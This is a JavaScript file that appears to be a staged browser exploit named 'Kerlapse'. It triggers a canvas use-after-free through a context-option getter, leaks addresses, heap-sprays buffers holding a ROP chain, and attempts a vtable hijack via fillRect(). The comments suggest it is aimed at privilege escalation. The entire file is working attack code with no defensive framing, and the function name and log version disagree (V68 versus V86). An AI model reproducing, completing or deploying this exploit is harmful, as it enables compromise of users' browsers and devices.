window.runKerlapseV68 = async function() {
    KerUtils.log("Main", "=== STARTING KERLAPSE V86 (MICRO-SPRAY) ===", "info");

    try {
        KerUtils.log("Stage 1", "Triggering Canvas UAF...", "info");
        for(let i=0; i<10; i++) { let c = document.createElement('canvas'); c.getContext('2d'); }
        
        const canvas = document.createElement('canvas');
        canvas.width = 768; canvas.height = 768;
        document.body.appendChild(canvas);

        let staleWrapper = null;
        try {
            canvas.getContext('bitmaprenderer', {
                get alpha() {
                    staleWrapper = canvas.getContext('2d');
                    staleWrapper.lineWidth = 1.2345e-300; // Marker setzen
                    return false;
                }
            });
        } catch (e) { KerUtils.log("Stage 1", "UAF Ex: " + e.message, "error"); }
        
        if (!staleWrapper) throw new Error("UAF failed.");
        await new Promise(r => setTimeout(r, 150));
        KerUtils.log("Stage 2", "UAF Triggered. Overlap set.", "success");

        // Stage 3: Addrof Leak (Versucht den Marker zu lesen)
        let structAddress = await KerAddrof.leakAddress(staleWrapper);

        // Stage 4: ROP Chain & Micro-Spray
        let ropChain = KerRop.buildChain();
        
        KerUtils.log("Stage 4", `Spraying ${KerOffsets.SPRAY_COUNT} micro-buffers (${KerOffsets.ARRAY_BYTES} bytes)...`, "info");
        let spray = [];
        for (let i = 0; i < KerOffsets.SPRAY_COUNT; i++) {
            // Uint8Array(768) statt BigUint64Array(96)
            let arr = new Uint8Array(KerOffsets.ARRAY_BYTES);
            
            // ROP Chain am Anfang platzieren
            arr.set(ropChain, 0); 
            
            // Marker am Ende platzieren, um Overlap zu erkennen
            KerRop.applyMarker(arr.buffer); 
            
            spray.push(arr);
        }

        KerUtils.log("Stage 6", "Triggering VTable Hijack via fillRect()...", "warn");
        staleWrapper.fillRect(0, 0, 10, 10);
        
        KerUtils.log("Stage 6", "SURVIVED: VTable Hijack failed. (Or it worked, but sysretq failed).", "error");

    } catch(e) {
        KerUtils.log("FATAL", e.message, "error");
    }
};
